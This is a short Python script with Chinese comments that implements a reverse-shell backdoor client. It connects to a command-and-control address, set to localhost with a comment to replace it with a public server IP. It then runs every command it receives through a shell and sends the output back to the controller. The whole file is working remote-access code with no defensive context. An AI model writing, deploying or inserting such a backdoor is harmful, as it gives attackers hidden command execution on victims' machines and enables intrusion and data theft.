import socket
import subprocess


def connect_to_c2():
    # 控制端（服务器）的 IP 和 监听端口
    C2_IP = "127.0.0.1"  # 本地测试用，公网需替换为服务器公网IP
    C2_PORT = 9999

    # 创建一个 TCP Socket 连接
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

    try:
        client.connect((C2_IP, C2_PORT))
        print("[+] 成功连接到控制端，等待指令...")
    except Exception as e:
        print(f"[-] 连接失败: {e}")
        return

    while True:
        try:
            # 接收控制端发来的命令（最大 4096 字节）
            command = client.recv(4096).decode('utf-8')

            if not command:
                break
            if command.lower() == 'exit':
                break

            # 执行收到的系统命令
            # subprocess.PIPE 可以捕获命令的输出流和错误流
            shell = subprocess.Popen(
                command,
                shell=True,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                stdin=subprocess.PIPE
            )

            # 获取命令执行的结果（正确输出或报错信息）
            stdout, stderr = shell.communicate()
            output = stdout + stderr

            # 如果命令没有输出（例如 cd 或是创建文件夹），返回一个确认信息
            if len(output) == 0:
                output = b"[+] Command executed successfully.\n"

            # 将结果发送回控制端
            client.send(output)

        except Exception as e:
            client.send(f"[-] 执行出错: {str(e)}".encode('utf-8'))
            break

    client.close()


if __name__ == "__main__":
    connect_to_c2()


